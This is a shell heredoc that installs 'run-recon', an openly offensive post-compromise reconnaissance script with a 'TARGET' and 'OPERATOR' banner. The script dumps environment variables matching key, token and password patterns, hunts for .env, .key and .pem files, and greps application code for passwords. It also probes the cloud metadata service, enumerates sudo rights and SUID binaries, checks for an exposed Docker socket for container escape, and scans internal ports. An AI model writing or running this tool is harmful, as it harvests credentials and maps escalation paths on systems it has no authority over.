python3 << 'PYEOF'
content = open('/usr/local/bin/run-recon', 'w')
content.write("""#!/bin/bash
R='\\e[31m' G='\\e[32m' Y='\\e[33m' C='\\e[36m' X='\\e[0m'
clear
echo -e "${R}"
echo "  ██████╗ ██╗  ██╗ ██████╗ ██████╗ ████████╗"
echo "  ██╔════╝╚██╗██╔╝ ██╔══██╗██╔══██╗╚══██╔══╝"
echo "  ██║      ╚███╔╝  ██████╔╝██║  ██║   ██║   "
echo "  ██║      ██╔██╗  ██╔═══╝ ██║  ██║   ██║   "
echo "  ╚██████╗██╔╝ ██╗ ██║     ██████╔╝   ██║   "
echo "   ╚═════╝╚═╝  ╚═╝ ╚═╝     ╚═════╝    ╚═╝   "
echo -e "${X}"
echo -e "${Y}  [*] TARGET: $(hostname) | $(date)${X}"
echo -e "${Y}  [*] OPERATOR: $(whoami)${X}"
echo ""
section(){ echo -e "\\n${C}┌─────────────────────────────────────────┐${X}"; echo -e "${C}│  ${R}[+] $1${C}$(printf "%*s" $((41-${#1}-5)) "")│${X}"; echo -e "${C}└─────────────────────────────────────────┘${X}"; }
section "IDENTITY & PRIVILEGES"
id
sudo -l 2>/dev/null && echo -e "${R}[!!] SUDO ACCESS FOUND${X}"
section "OS & KERNEL"
uname -a
cat /etc/os-release 2>/dev/null | grep -E "NAME|VERSION"
section "ENVIRONMENT SECRETS"
printenv | grep -iE "key|secret|token|pass|database|url|api|auth|jwt|redis|postgres|mongo" | sort
section "SENSITIVE FILE HUNT"
find / -name "*.env" -o -name ".env" -o -name "*.key" -o -name "*.pem" -o -name "*.p12" 2>/dev/null
section "HARDCODED SECRETS IN CODE"
grep -rn "password" /app --include="*.py" 2>/dev/null | head -20
section "NETWORK RECON"
cat /etc/hosts
cat /etc/resolv.conf
ip addr 2>/dev/null
ss -tulnp
section "CLOUD METADATA"
curl -s --max-time 3 http://169.254.169.254/latest/meta-data/ && echo -e "${R}[!!] METADATA EXPOSED${X}" || echo "[-] No metadata"
section "RUNNING PROCESSES"
ps aux | grep -vE "^\\[|grep" | head -20
section "SUID BINARIES"
find / -perm -4000 2>/dev/null | while read f; do echo -e "${R}[SUID] $f${X}"; done
section "CAPABILITIES"
cat /proc/self/status | grep Cap
section "CONTAINER ESCAPE"
ls /.dockerenv 2>/dev/null && echo -e "${R}[!!] DOCKER${X}" || echo "[-] Not docker"
ls -la /var/run/docker.sock 2>/dev/null && echo -e "${R}[!!] SOCKET EXPOSED${X}" || echo "[-] Socket not exposed"
cat /proc/1/cgroup | head -5
section "INSTALLED TOOLS"
for t in python3 curl wget nc nmap gcc psql redis-cli perl ruby; do which $t 2>/dev/null && echo -e "${G}[+] $t: $(which $t)${X}"; done
section "INTERNAL PORT SCAN"
for port in 80 443 3000 5000 5432 6379 8000 8080 27017; do (echo >/dev/tcp/localhost/$port) 2>/dev/null && echo -e "${R}[OPEN] $port${X}" || echo "[-] $port closed"; done
echo -e "\\n${R}  [*] RECON COMPLETE — $(date)${X}\\n"
""")
content.close()
import os
os.chmod('/usr/local/bin/run-recon', 0o755)
print('[+] run-recon installed! Type: run-recon')
PYEOF
